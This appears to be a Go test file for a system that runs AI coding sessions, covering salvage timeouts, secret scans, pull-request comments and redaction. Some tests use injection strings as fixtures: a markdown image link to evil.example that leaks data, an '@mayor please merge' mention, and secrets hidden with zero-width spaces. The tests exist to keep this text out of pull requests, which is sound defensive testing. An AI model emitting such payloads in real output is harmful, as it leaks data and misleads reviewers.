		{StagePR, "the pull request u is open, and the host answers its head as eeeeeeeeee. The branch b" + movedOnTheHost, movedOnTheHost},
		{StageGate, "the gate failed test", " is at origin at aaaaaaaaaa."},
	} {
		svc, _, p := blockedAt(t)
		copy, err := Kept(p, boundRun)
		if err != nil {
			t.Fatal(err)
		}
		copy.Status, copy.Uncommitted, copy.Failure = ticket.StatusFailed, []string{"notes.txt"}, &ticket.RunFailure{Stage: c.stage, Reason: c.reason}
		moved, _, err := FailDead(t.Context(), svc, copy, reasonGoneForTest, at)
		if err != nil {
			t.Fatal(err)
		}
		last := moved.Comments[len(moved.Comments)-1].Text
		if !strings.HasSuffix(last, c.end+"\nLeft uncommitted, and not on the branch: notes.txt") || strings.Count(last, "is at origin at") != map[string]int{StagePR: 0, StageGate: 1}[c.stage] {
			t.Errorf("at %s: %q", c.stage, last)
		}
	}
}

// A search the salvage's bound cut short says so, and that the verified commit
// waits in the clone the sweep spares; another search that did not finish is
// said as before. A gate-again's refusal of a last run failed at the scan
// names both causes, a secret found and a search that did not finish, and
// takes up neither; it says nothing of when the bound was cut, whose start
// differs by how the session ended.
func TestAScanTheSalvageCutShortIsSaid(t *testing.T) {
	was := salvageTimeout
	salvageTimeout = time.Millisecond
	t.Cleanup(func() { salvageTimeout = was })
	run, stop := context.WithCancel(t.Context())
	stop()
	salvage, cancel := (&attempt{ctx: run, rec: &ticket.RunRecord{SessionEnd: ticket.SessionServer}}).salvage()
	defer cancel()
	<-salvage.Done()
	tip, err := strings.Repeat("a", 40), errors.New("git cat-file: signal: terminated")
	if got := unsearched(salvage, err, tip); got != "the search of the branch's commits for the secrets the run holds did not finish within the salvage's bound of 1ms, so it is not pushed (git cat-file: signal: terminated). Its verified commit aaaaaaaaaa waits in the run's clone, which the Builder's next run spares" {
		t.Errorf("cut short by the salvage's bound: %q", got)
	}
	if got := unsearched(t.Context(), err, tip); got != "the branch's commits could not be searched for the secrets the run holds, so it is not pushed: git cat-file: signal: terminated" {
		t.Errorf("another search that did not finish: %q", got)
	}
	for _, reason := range []string{"the branch is not pushed: commit aaaaaaaaaa holds the login token (as written) in the file `dev.env`", unsearched(salvage, err, tip)} {
		prev := &ticket.RunRecord{RunID: boundRun, VerifiedCommit: tip, Failure: &ticket.RunFailure{Stage: StageScan, Reason: reason}}
		if got := scanRefused(prev); got != "its last run, "+boundRun+", failed at the secret scan, which found a secret in its branch or did not finish, and a gate-again takes up neither: that branch is never pushed" {
			t.Errorf("the refusal: %q", got)
		}
	}
}

// salvageBounded waits for the salvage to end, and holds it to have ended at
// its bound from the moment from, the run's context's end or the salvage's
// start, or a moment before: no sooner than salvageTimeout after it, and
// sooner than one and two fifths of it, so that a timer built longer than the
// bound fails as one built shorter does.
func salvageBounded(t *testing.T, salvage context.Context, from time.Time) {
	t.Helper()
	select {
	case <-salvage.Done():
	case <-time.After(10 * time.Second):
		t.Fatal("the salvage did not end")
	}
	if took := time.Since(from); took < salvageTimeout || took >= salvageTimeout*7/5 || !errors.Is(context.Cause(salvage), errSalvageBound) {
		t.Errorf("the salvage ended %s after its bound's start, its bound %s, with %v", took, salvageTimeout, context.Cause(salvage))
	}
}

// A successful session's salvage ends salvageTimeout, here shortened, after
// the run's context ends, whatever ended it, and not before: it goes on past
// the bound while the run's context is alive, and ends the bound after an
// interrupt (the daemon's stop is one to the run) or the deadline, with
// errSalvageBound; a salvage made once the run's context had ended has the
// bound from its start. Its own cancel ends it at once, with no bound's cause.
func TestTheSalvagesBoundCountsFromTheRunsEnd(t *testing.T) {
	was := salvageTimeout
	salvageTimeout = time.Second
	t.Cleanup(func() { salvageTimeout = was })
	success := func(ctx context.Context) *attempt {
		return &attempt{ctx: ctx, rec: &ticket.RunRecord{SessionEnd: ticket.SessionSuccess}}
	}
	for _, c := range []struct {
		name string
		// run is the run's context, and end ends it, or waits for it to end,
		// and returns the moment it ended at or a moment before.
		run func(t *testing.T) (ctx context.Context, end func() time.Time)
	}{
		{"an interrupt", func(t *testing.T) (context.Context, func() time.Time) {
			ctx, cancel := context.WithCancel(t.Context())
			return ctx, func() time.Time {
				at := time.Now()
				cancel()
				return at
			}
		}},
		{"the deadline", func(t *testing.T) (context.Context, func() time.Time) {
			deadline := time.Now().Add(2 * salvageTimeout)
			ctx, cancel := context.WithDeadlineCause(t.Context(), deadline, &TimeLimitError{Limit: config.Duration(time.Hour)})
			t.Cleanup(cancel)
			return ctx, func() time.Time {
				<-ctx.Done()
				return deadline
			}
		}},
	} {
		t.Run(c.name, func(t *testing.T) {
			run, end := c.run(t)
			salvage, cancel := success(run).salvage()
			defer cancel()
			time.Sleep(salvageTimeout * 3 / 2)
			if salvage.Err() != nil {
				t.Fatalf("the salvage ended while the run's context was alive: %v", context.Cause(salvage))
			}
			salvageBounded(t, salvage, end())
		})
	}
	t.Run("a run's context ended before the salvage", func(t *testing.T) {
		run, stop := context.WithCancel(t.Context())
		stop()
		from := time.Now()
		salvage, cancel := success(run).salvage()
		defer cancel()
		salvageBounded(t, salvage, from)
	})
	t.Run("the salvage's own cancel", func(t *testing.T) {
		salvage, cancel := success(t.Context()).salvage()
		cancel()
		if err := salvage.Err(); !errors.Is(err, context.Canceled) || errors.Is(context.Cause(salvage), errSalvageBound) {
			t.Errorf("the salvage's own cancel: %v, %v", err, context.Cause(salvage))
		}
	})
}

// An unsuccessful session's salvage has salvageTimeout, here shortened, from
// its own start, whatever ended the session, the run's context alive and its
// deadline later: the salvage is cut at its bound, and the failure the run
// then writes, a search the bound cut short, carries no time_limit cause, the
// deadline not having come.
func TestAnUnsuccessfulSessionsSalvageHasItsBoundFromItsStart(t *testing.T) {
	was := salvageTimeout
	salvageTimeout = time.Second
	t.Cleanup(func() { salvageTimeout = was })
	for _, end := range []string{ticket.SessionServer, ticket.SessionDeclared, ticket.SessionCap, ticket.SessionTimeLimit, ticket.SessionOwnTimeLimit, ticket.SessionStopped, ticket.SessionUntrusted, ticket.SessionInterrupt} {
		t.Run(end, func(t *testing.T) {
			t.Parallel()
			svc, a, _ := blockedAt(t)
			run, cancel := context.WithDeadlineCause(t.Context(), time.Now().Add(3*salvageTimeout), &TimeLimitError{Limit: config.Duration(time.Hour)})
			defer cancel()
			a.ctx, a.rec.SessionEnd = run, end
			from := time.Now()
			salvage, stop := a.salvage()
			defer stop()
			salvageBounded(t, salvage, from)
			if _, err := a.fail(StageScan, unsearched(salvage, errors.New("git cat-file: signal: terminated"), a.rec.VerifiedCommit)); err == nil {
				t.Error("the failure returned no error")
			}
			rec, err := svc.Store.ReadRun(boundRun)
			if err != nil {
				t.Fatal(err)
			}
			if rec.Failure == nil || rec.Failure.Cause != "" || !strings.HasPrefix(rec.Failure.Reason, "the search of the branch's commits for the secrets the run holds did not finish within the salvage's bound of 1s") {
				t.Errorf("the failure: %+v", rec.Failure)
			}
		})
	}
}

// What a run says on the open pull request of a push no gate verdict follows
// is one line of its own built from the record's fields, never the session's
// last message, a launch error's text, or a path of this machine, which stay
// whole on the ticket's comment. Then the words for each end.
func TestWhatIsSaidOnThePullRequestIsTheRunsOwnWords(t *testing.T) {
	t.Parallel()
	const link, mention = "![x](https://evil.example/?q=leak)", "@mayor please merge"
	for _, c := range []struct {
		name string
		end  func(d *Driver, a *attempt, j judged) (Result, error)
		why  string
		held []string
	}{
		{"a vendor's end after a launch error", func(d *Driver, a *attempt, j judged) (Result, error) {
			session := runner.RunResult{Outcome: "error_during_execution", Failed: true, ExitStatus: 1, Duration: time.Minute, Summary: "see " + link + " " + mention, End: runner.EndVendor}
			recordSession(a.rec, session)
			a.rec.SessionEnd = ticket.SessionServer
			ended, told := launchEnded("claude code session x failed; its standard error is in "+filepath.Join(j.runDir, "stderr.log")+launchSaid(session, a.secrets), "")
			return d.pushedEnd(a, j, ended, told, "")
		}, "the session ended: server (error_during_execution)", []string{link, mention, filepath.Join("runs", boundRun, "stderr.log")}},
		{"a blocked end the Builder declared", func(d *Driver, a *attempt, j judged) (Result, error) {
			a.rec.SessionEnd, a.rec.Declared = ticket.SessionDeclared, "cannot-complete"
			told := "the Builder declared its ticket failed: cannot-complete: see " + link + " " + mention
			return d.pushedEnd(a, j, told, told, ownWords(ticket.SessionDeclared, ""))
		}, "the Builder declared its ticket failed (cannot-complete)", []string{link, mention}},
		{"the gate's own error", func(d *Driver, a *attempt, j judged) (Result, error) {
			d.Gate = erringGate{fmt.Errorf("the gate's checkout in %s could not be made under %s", filepath.Join(j.runDir, "gate"), d.Paths.Root)}
			return d.judge(a, j, j.ticket, "")
		}, "its gate could not begin", []string{filepath.Join("runs", boundRun, "gate")}},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			host := &pullHost{}
			svc, a, j := keptWorld(t, host)
			host.pull = roundPull(a.rec.Branch)
			d := &Driver{Paths: config.Paths{Root: filepath.Dir(filepath.Dir(j.runDir))}, Config: config.Default(), Gate: passingGate{}, Project: "proj"}
			if _, err := c.end(d, a, j); err == nil || len(host.said) != 1 || !strings.Contains(host.said[0], "no gate judged it: "+c.why+". It is not to be merged") {
				t.Fatalf("%v; said %q", err, host.said)
			}
			// Said under a minute of its own, not the records' five.
			if host.within <= 0 || host.within > unjudgedTimeout {
				t.Errorf("said within %s of its bound", host.within)
			}
			last := lastComment(t, svc, a)
			for _, part := range append(c.held, d.Paths.Root) {
				if strings.Contains(host.said[0], part) {
					t.Errorf("said on the pull request %q: %q", part, host.said[0])
				}
			}
			for _, part := range c.held {
				if !strings.Contains(last, part) {
					t.Errorf("the ticket's comment lacks %q: %q", part, last)
				}
			}
		})
	}
	for want, rec := range map[string]ticket.RunRecord{
		"the session ended: server (error_during_execution)":                             {SessionEnd: ticket.SessionServer, Outcome: "error_during_execution"},
		"the session ended: interrupt":                                                   {SessionEnd: ticket.SessionInterrupt},
		"the session ended: untrusted (success)":                                         {SessionEnd: ticket.SessionUntrusted, Outcome: "success"},
		"the Builder declared its ticket failed (cannot-complete)":                       {SessionEnd: ticket.SessionDeclared, Declared: "cannot-complete", Outcome: "success"},
		"the session reached a cap of its own (error_max_turns)":                         {SessionEnd: ticket.SessionCap, Outcome: "error_max_turns"},
		"the run's time limit passed":                                                    {SessionEnd: ticket.SessionTimeLimit},
		"the session's own time limit passed":                                            {SessionEnd: ticket.SessionOwnTimeLimit},
		"the session was stopped at its own time limit, or for breaking the run's rules": {SessionEnd: ticket.SessionStopped},
		"": {SessionEnd: ticket.SessionSuccess},
	} {
		if got := unjudgedWhy(&rec); got != want {
			t.Errorf("%s: %q, want %q", rec.SessionEnd, got, want)
		}
	}
}

// A gate-again that finds no pull request open after a gate that passed asks
// for the branch's pull requests in any state, and one the host answers merged
// or closed at the verified commit ends the run in_review naming it, nothing
// opened; one of another head commit, or of another branch, is passed over and
// one opened, as where none is listed. A host that does not answer the ask
// fails the run at pull-request, naming the gate-again.
func TestNoSecondPullRequestIsOpenedForASettledBranch(t *testing.T) {
	t.Parallel()
	verified := strings.Repeat("a", 40)
	const settledPR = "https://github.com/org/api/pull/5"
	for _, c := range []struct {
		name    string
		listed  func(branch string) []codehost.PullState
		listErr error
		opened  int
		said    string
	}{
		{"merged at the verified commit", func(b string) []codehost.PullState {
			return []codehost.PullState{listedAs(b, verified, codehost.PullMerged)}
		}, nil, 0,
			"found the pull request `" + settledPR + "` merged once its gate passed commit `aaaaaaaaaa`"},
		{"closed at the verified commit", func(b string) []codehost.PullState {
			return []codehost.PullState{listedAs(b, verified, codehost.PullClosed)}
		}, nil, 0,
			"found the pull request `" + settledPR + "` closed without merging once its gate passed"},
		// The closed one is another pull request of the branch: the merged one
		// is named, whichever the list gives first.
		{"closed and merged", func(b string) []codehost.PullState {
			closed := listedAs(b, verified, codehost.PullClosed)
			closed.Number, closed.URL = 4, "https://github.com/org/api/pull/4"
			return []codehost.PullState{closed, listedAs(b, verified, codehost.PullMerged)}
		}, nil, 0, "`" + settledPR + "` merged once"},
		{"merged at another head", func(b string) []codehost.PullState {
			return []codehost.PullState{listedAs(b, pastIt, codehost.PullMerged)}
		}, nil, 1, "Run " + boundRun + " opened "},
		{"closed on another branch", func(b string) []codehost.PullState {
			return []codehost.PullState{listedAs(b+"-another", verified, codehost.PullClosed)}
		}, nil, 1, "Run " + boundRun + " opened "},
		{"none listed", func(string) []codehost.PullState { return nil }, nil, 1, "Run " + boundRun + " opened "},
		{"the host not answering", func(string) []codehost.PullState { return nil }, errors.New("GitHub answered 502"), 0,
			"the code host was not asked whole for the pull requests of "},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			svc, a, p := blockedAt(t)
			tk, err := svc.Store.ReadTicket(a.rec.Ticket)
			if err != nil {
				t.Fatal(err)
			}
			host := &movedHost{head: verified, all: c.listed(a.rec.Branch), allErr: c.listErr}
			d := &Driver{Paths: p, Config: config.Default(), Gate: passingGate{}, Project: "proj"}
			res, err := d.judge(a, judged{
				ticket: tk, host: host, hostRepo: codehost.Repo{Host: codehost.GitHubHost, Owner: "org", Name: "api"},
				repo:      vcs.BuilderRepo{Clone: filepath.Join(t.TempDir(), "clone")},
				collected: vcs.Collected{Branch: vcs.Branch{Name: a.rec.Branch, Ticket: tk.ID, Base: a.rec.BaseCommit}, Tip: verified},
				runDir:    p.Run(boundRun), home: t.TempDir(), warn: func(string, ...any) {}, atOrigin: true,
			}, tk, "")
			rec, _ := svc.Store.ReadRun(boundRun)
			last := lastComment(t, svc, a)
			if host.opens != c.opened || !strings.Contains(last, c.said) {
				t.Fatalf("%+v, %v; %d opened; the comment %q", res, err, host.opens, last)
			}
			switch {
			case c.listErr != nil && (err == nil || res.Failure == nil || res.Failure.Stage != StagePR || !strings.Contains(last, "--gate-again") || rec.PRURL != ""):
				t.Errorf("a host not answering: %+v, %v; the record names %q", res, err, rec.PRURL)
			case c.listErr == nil && c.opened == 0 && (err != nil || res.Status != ticket.StatusInReview || res.PRURL != settledPR || rec.PRURL != settledPR):
				t.Errorf("settled: %+v, %v; the record names %q", res, err, rec.PRURL)
			case c.opened == 1 && (err != nil || res.Status != ticket.StatusInReview || rec.PRURL != "https://github.com/org/api/pull/7"):
				t.Errorf("opened: %+v, %v; the record names %q", res, err, rec.PRURL)
			}
		})
	}
}

// listedAs is the pull request numbered 5 as the host lists it in any state:
// of branch, its head at head, into main in its own repository, in state.
func listedAs(branch, head, state string) codehost.PullState {
	return codehost.PullState{Number: 5, URL: "https://github.com/org/api/pull/5", State: state, Head: head, HeadBranch: branch, BaseBranch: "main", HeadRepo: "org/api", HeadRepoID: 1, BaseRepoID: 1}
}

// An end of a push no gate verdict follows takes the stop's cause before it
// asks the host, so a comment that crosses the run's deadline leaves a
// vendor's failure at session, and the gate's own error, with no cause, which
// the daemon's judgement takes as before (retry_test); the reason may still
// say the stop came.
func TestTheStopsCauseIsTakenBeforeTheAsk(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name  string
		end   func(d *Driver, a *attempt, j judged) (Result, error)
		stage string
	}{
		{"a vendor's end after its push", func(d *Driver, a *attempt, j judged) (Result, error) {
			a.rec.SessionEnd, a.rec.Outcome = ticket.SessionServer, "error_during_execution"
			return d.pushedEnd(a, j, "the session ended as \"error_during_execution\" with exit status 1", "", "")
		}, StageSession},
		{"the gate's own error", func(d *Driver, a *attempt, j judged) (Result, error) {
			d.Gate = erringGate{errors.New("the gate's checkout could not be made")}
			return d.judge(a, j, j.ticket, "")
		}, StageGate},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			host := &pullHost{}
			svc, a, j := keptWorld(t, host)
			host.pull = roundPull(a.rec.Branch)
			deadline, cancel := context.WithCancelCause(t.Context())
			a.ctx = deadline
			host.onComment = func() { cancel(&TimeLimitError{Limit: config.Duration(time.Hour)}) }
			d := &Driver{Paths: config.Paths{Root: t.TempDir()}, Config: config.Default(), Gate: passingGate{}, Project: "proj"}
			res, err := c.end(d, a, j)
			rec, rerr := svc.Store.ReadRun(boundRun)
			if err == nil || rerr != nil || len(host.said) != 1 || res.Failure == nil || rec.Failure.Stage != c.stage || rec.Failure.Cause != "" ||
				!strings.HasPrefix(rec.Failure.Reason, "the run's time limit of 1h0m0s passed. ") {
				t.Errorf("%+v, %v; said %q; the record's failure %+v, %v", res, err, host.said, rec.Failure, rerr)
			}
		})
	}
}

// A stop during judge's first ask of the host for the open pull request goes
// through the unjudged push's words before the run fails at pull-request, the
// second ask made under the ask's own bound, so the pull request is told as of
// the success path's stop.
func TestAStopDuringTheFirstLookupIsToldOnThePullRequest(t *testing.T) {
	t.Parallel()
	host := &pullHost{}
	_, a, j := keptWorld(t, host)
	host.pull = roundPull(a.rec.Branch)
	run, cancel := context.WithCancel(t.Context())
	a.ctx = run
	asks := 0
	host.onList = func() {
		if asks++; asks == 1 {
			cancel()
		}
	}
	d := &Driver{Paths: config.Paths{Root: t.TempDir()}, Config: config.Default(), Gate: passingGate{}, Project: "proj"}
	res, err := d.judge(a, j, j.ticket, "")
	if err == nil || res.Failure == nil || res.Failure.Stage != StagePR || res.Failure.Cause != ticket.CauseInterrupt || asks != 2 || len(host.said) != 1 ||
		host.said[0] != "7: saasy run "+boundRun+" pushed commit "+atOrigin+", and no gate judged it: the run was interrupted. It is not to be merged as it stands: a later run of the ticket judges it, or the ticket waits for a person." {
		t.Errorf("%+v, %v; asked %d times; said %q", res, err, asks, host.said)
	}
}

// leasedRepo is a Builder's repository for a run's push with no git: its
// commits hold nothing the scan finds, and origin refuses its push under the
// lease, as it refuses a round's whose branch was deleted or moved since the
// round's claim.
type leasedRepo struct{}

func (leasedRepo) EachWritten(context.Context, vcs.Collected, func(vcs.Written, io.Reader) error) error {
	return nil
}

func (leasedRepo) pushVia(_ context.Context, _ vcs.Origin, c vcs.Collected) error {
	return &vcs.LeaseRefusedError{Branch: c.Branch.Name, From: c.Branch.From}
}

// A round's push its lease refused, the branch deleted or moved at origin
// since the claim, fails the run at push, its reason naming the branch, the
// commit the round continued, and the pull request the round had as the place
// to look, and no gate-again; the record does not say pushed, names that pull
// request, and nothing is opened.
func TestARoundsPushItsLeaseRefusedFailsAtPush(t *testing.T) {
	t.Parallel()
	host := &pullHost{}
	svc, a, j := keptWorld(t, host)
	a.rec.Pushed, a.pull, j.collected.Branch.From = false, keptPR, continued
	stage, reason := (&Driver{Project: "proj"}).push(t.Context(), a, &j, leasedRepo{}, "")
	res, err := a.fail(stage, reason)
	rec, rerr := svc.Store.ReadRun(boundRun)
	last := lastComment(t, svc, a)
	want := "origin no longer holds " + a.rec.Branch + " at cccccccccc, the commit the round continued: the branch was deleted or moved on the code host since the round's claim, a person's act, so nothing is pushed. Look at the pull request " + keptPR + ": the ticket waits for a person"
	if stage != StagePush || err == nil || res.Status != ticket.StatusFailed || rerr != nil || rec.Pushed || rec.PRURL != keptPR || !strings.HasPrefix(rec.Failure.Reason, want) ||
		strings.Contains(last, "gate-again") || strings.Contains(err.Error(), "gate-again") || strings.Contains(last, "is at origin at") || host.opened != 0 {
		t.Errorf("%+v, %v; the record %+v, %v; the comment %q", res, err, rec, rerr, last)
	}
}

// A round that had a pull request at its claim, none open after a gate that
// passed and none at the verified commit in the list in any state, asks the
// host for that one by its number: merged, closed, or into another base at the
// commit it continued, the run ends in_review naming it, nothing opened, its
// comment saying the round's commit is on the branch and in no merge; open
// into the base again, it is kept; at another head, the run fails at
// pull-request; a round with none at its claim opens one.
func TestTheClaimedPullRequestIsAskedForByItsNumber(t *testing.T) {
	t.Parallel()
	inNoMerge := "The host answers its head as `cccccccccc`, the commit the round continued: the round's commit `aaaaaaaaaa` is on the branch and in no merge"
	for _, c := range []struct {
		name, claimed string
		again         func(pr *codehost.PullState)
		status, said  string
		asked, opened int
	}{
		{"merged during the session", keptPR, func(pr *codehost.PullState) { pr.State = codehost.PullMerged }, ticket.StatusInReview, "found the pull request `" + keptPR + "` merged once its gate passed commit `aaaaaaaaaa`", 1, 0},
		{"closed during the session", keptPR, func(pr *codehost.PullState) { pr.State = codehost.PullClosed }, ticket.StatusInReview, "`" + keptPR + "` closed without merging once", 1, 0},
		{"retargeted during the session", keptPR, func(pr *codehost.PullState) { pr.BaseBranch = "release" }, ticket.StatusInReview, "`" + keptPR + "` open into release, not into main once", 1, 0},
		{"open into the base again", keptPR, func(pr *codehost.PullState) { pr.Head = atOrigin }, ticket.StatusInReview, "round `2` pushed `aaaaaaaaaa`: run " + boundRun + " keeps the pull request " + keptPR, 1, 0},
		{"at another head", keptPR, func(pr *codehost.PullState) { pr.Head, pr.State = pastIt, codehost.PullMerged }, ticket.StatusFailed, movedOnTheHost, 1, 0},
		{"none at its claim", "", nil, ticket.StatusInReview, "Run " + boundRun + " opened " + keptPR, 0, 1},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			host := &pullHost{movedHost: movedHost{head: atOrigin}}
			svc, a, j := keptWorld(t, host)
			host.pull = roundPull(a.rec.Branch)
			host.pull.State = codehost.PullClosed
			if c.again != nil {
				again := roundPull(a.rec.Branch)
				again.Head = continued
				c.again(&again)
				host.again = &again
			}
			a.pull, a.rec.ContinuedCommit = c.claimed, continued
			d := &Driver{Paths: config.Paths{Root: t.TempDir()}, Config: config.Default(), Gate: passingGate{}, Project: "proj"}
			res, err := d.judge(a, j, j.ticket, "")
			rec, _ := svc.Store.ReadRun(boundRun)
			last := lastComment(t, svc, a)
			settled := c.status == ticket.StatusInReview && c.asked == 1 && !strings.HasPrefix(c.said, "round")
			if res.Status != c.status || rec.PRURL != keptPR || !strings.Contains(last, c.said) || settled != strings.Contains(last, inNoMerge) || host.asked != c.asked || host.opened != c.opened {
				t.Errorf("%+v, %v; the record names %q; asked %d, opened %d; the comment %q", res, err, rec.PRURL, host.asked, host.opened, last)
			}
			if settled && (err != nil || len(host.requested) != 0) {
				t.Errorf("settled: %v; asked again of %v", err, host.requested)
			}
		})
	}
}

// The vendor's outcome is said on the pull request only where it reads as a
// name; one holding a path, a mention, or an image link, or too long for a
// name, is left out, the end said by its session_end alone.
func TestAnOutcomeThatIsNoNameIsLeftOffThePullRequest(t *testing.T) {
	t.Parallel()
	for _, outcome := range []string{"/Users/someone/.saasy/runs/x/stderr.log", "@mayor please merge", "![x](https://evil.example/?q=leak)", strings.Repeat("e", 41)} {
		for end, want := range map[string]string{ticket.SessionServer: "the session ended: server", ticket.SessionCap: "the session reached a cap of its own"} {
			if got := unjudgedWhy(&ticket.RunRecord{SessionEnd: end, Outcome: outcome}); got != want {
				t.Errorf("%s with the outcome %q: %q, want %q", end, outcome, got, want)
			}
		}
	}
	host := &pullHost{}
	_, a, j := keptWorld(t, host)
	host.pull = roundPull(a.rec.Branch)
	a.rec.SessionEnd, a.rec.Outcome = ticket.SessionServer, "@mayor see ![x](https://evil.example/?q=leak)"
	if _, err := (&Driver{Project: "proj"}).pushedEnd(a, j, "the vendor ended it", "", ""); err == nil || len(host.said) != 1 ||
		!strings.Contains(host.said[0], "no gate judged it: the session ended: server. It is not") || strings.Contains(host.said[0], "@mayor") || strings.Contains(host.said[0], "evil") {
		t.Errorf("%v; said %q", err, host.said)
	}
}

// The head the host answers for the branch's pull request, which the hold
// refuses, is named made printable, then redacted, and only then cut: a
// branch's name that holds one of the run's secrets across its cut prints the
// redaction's mark, and no part of the secret.
func TestAHeadsNameIsCutAfterTheRunsRedaction(t *testing.T) {
	t.Parallel()
	host := &pullHost{}
	_, a, j := keptWorld(t, host)
	a.secrets = roundSecrets().held()
	before := a.rec.Branch + "-" + strings.Repeat("x", 110-len(a.rec.Branch)-1)
	host.pull = roundPull(before + testGitHub)
	_, err := (&Driver{Project: "proj"}).openPull(t.Context(), a, j)
	said := redact(printableLines(fmt.Sprint(err)), a.secrets)
	if !errors.Is(err, errPullNotHeld) || strings.Contains(said, testGitHub[:10]) || !strings.Contains(said, before+"[the GitHu...") {
		t.Errorf("the refusal: %q", said)
	}
}

// The names of a head the hold refuses are made printable by the run's whole
// filter before its redaction and the cut, so a branch's name holding one of
// the run's secrets split by a zero-width space across the cut prints the
// redaction's mark, and no part of the secret; the take's filter alone leaves
// the space, which no search finds.
func TestAHeadsNameIsMadePrintableWholeBeforeItsRedaction(t *testing.T) {
	t.Parallel()
	host := &pullHost{}
	_, a, j := keptWorld(t, host)
	a.secrets = roundSecrets().held()
	before := a.rec.Branch + "-" + strings.Repeat("x", 110-len(a.rec.Branch)-1)
	zeroWidth := string(rune(0x200b))
	host.pull = roundPull(before + testGitHub[:5] + zeroWidth + testGitHub[5:])
	_, err := (&Driver{Project: "proj"}).openPull(t.Context(), a, j)
	said := fmt.Sprint(err)
	if !errors.Is(err, errPullNotHeld) || strings.Contains(said, before) || !strings.Contains(said, "branch [removed: this text held") {
		t.Errorf("the refusal: %q", said)
	}
}

// The sweep of a continued run's clone: the clone is made at the commit its
// round continued, which its kept record names as continued_commit beside its
// base, and the sweep compares the clone's branch and HEAD with that commit,
// no second record read: a round killed before its verifying write with no
// commit of its own is removed, one with a commit beyond it is spared, and one
// whose continued run had pushed nothing, its continued_commit that run's own,
// is removed too; a round's record that names no continued commit keeps the
// clone. A round is told by its attempt: a first run's gate-again, which names
// round 1 and the run it continues, is compared with its base, and a round's
// limit record, which names no run it continues, with its continued commit.
func TestTheSweepComparesAContinuedCloneWithItsContinuedCommit(t *testing.T) {
	t.Parallel()
	base := strings.Repeat("b", 40)
	p := config.Paths{Root: t.TempDir()}
	keep := func(id string, change func(r *ticket.RunRecord)) string {
		r := &ticket.RunRecord{RunID: id, SchemaVersion: ticket.SchemaVersion, Project: "proj", Ticket: "ex-3f9a1c2", RunEntry: claude, Attempt: ticket.AttemptFirst,
			StartedAt: time.Now(), Machine: "host-a", Status: ticket.StatusInProgress, BuilderPart: ticket.BuilderPart{Builder: "api", Gate: []ticket.GateResult{}, Branch: "agent/api/ex-3f9a1c2", BaseCommit: base}}
		change(r)
		(&attempt{rec: r, dir: p.Run(id)}).keep("")
		return id
	}
	const nothing = "0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e8f"
	keep(nothing, func(r *ticket.RunRecord) {
		r.Status, r.Failure, r.Attempt, r.Continues, r.Round, r.ContinuedCommit = ticket.StatusFailed, &ticket.RunFailure{Stage: StageSession, Reason: "x"}, ticket.AttemptRound, boundRun, 1, continued
	})
	round := func(continues string) func(r *ticket.RunRecord) {
		return func(r *ticket.RunRecord) {
			r.Attempt, r.Continues, r.Round, r.ContinuedCommit = ticket.AttemptRound, continues, 2, continued
		}
	}
	killed := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e8a", round(boundRun))
	beyond := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e8b", round(boundRun))
	afterNothing := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e8c", round(nothing))
	unnamed := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e8d", func(r *ticket.RunRecord) { round(boundRun)(r); r.ContinuedCommit = "" })
	gateAgain := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e8e", func(r *ticket.RunRecord) { r.Continues, r.Round = boundRun, 1 })
	limited := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e89", func(r *ticket.RunRecord) { round("")(r); r.Status = ticket.StatusBlocked })
	tips := map[string]vcs.Tips{killed: {Branch: continued, Head: continued}, beyond: {Branch: pastIt, Head: pastIt}, afterNothing: {Branch: continued, Head: continued}, unnamed: {Branch: continued, Head: continued},
		gateAgain: {Branch: base, Head: base}, limited: {Branch: continued, Head: continued}}
	ask := func(run, _ string) (vcs.Tips, error) { return tips[run], nil }
	for run, want := range map[string]string{
		killed:       "",
		beyond:       "its branch is at eeeeeeeeee, not at the commit its round continued, and may hold work origin does not",
		afterNothing: "",
		unnamed:      "its record continues a run and names no commit its round continued, which its clone was made at, so whether it holds work origin does not is not known",
		gateAgain:    "",
		limited:      "",
	} {
		if got := unpushed(p, ask)(run); got != want {
			t.Errorf("%s: %q, want %q", run, got, want)
		}
	}
}

// A pull request the run finds settled reaches the note to each consumer of
// the Builder's contract as the host answered it, merged, never as in review.
func TestASettledPullRequestsNoteSaysWhatTheHostAnswered(t *testing.T) {
	t.Parallel()
	host := &pullHost{}
	svc, a, j := keptWorld(t, host)
	a.own.Builders = append(a.own.Builders, "web")
	merged := roundPull(a.rec.Branch)
	merged.State, merged.URL = codehost.PullMerged, keptPR
	j.open = &merged
	change := gate.ContractChange{Producer: "api", Consumers: []string{"web"}, Files: []string{"proto/user.proto"}, Ticket: j.ticket.ID, RunID: boundRun}
	if _, err := (&Driver{Project: "proj"}).settledPull(a, j, change); err != nil {
		t.Fatal(err)
	}
	files, err := os.ReadDir(svc.Store.Tickets())
	if err != nil {
		t.Fatal(err)
	}
	var notes []string
	for _, f := range files {
		if tk, err := svc.Store.ReadTicket(strings.TrimSuffix(f.Name(), ".json")); err == nil && tk.To == "web" {
			notes = append(notes, tk.Body)
		}
	}
	if len(notes) != 1 || !strings.Contains(notes[0], "its pull request is merged.") || strings.Contains(notes[0], "in review") || !strings.Contains(notes[0], "Pull request: "+keptPR) {
		t.Errorf("the consumers' notes: %q", notes)
	}
}
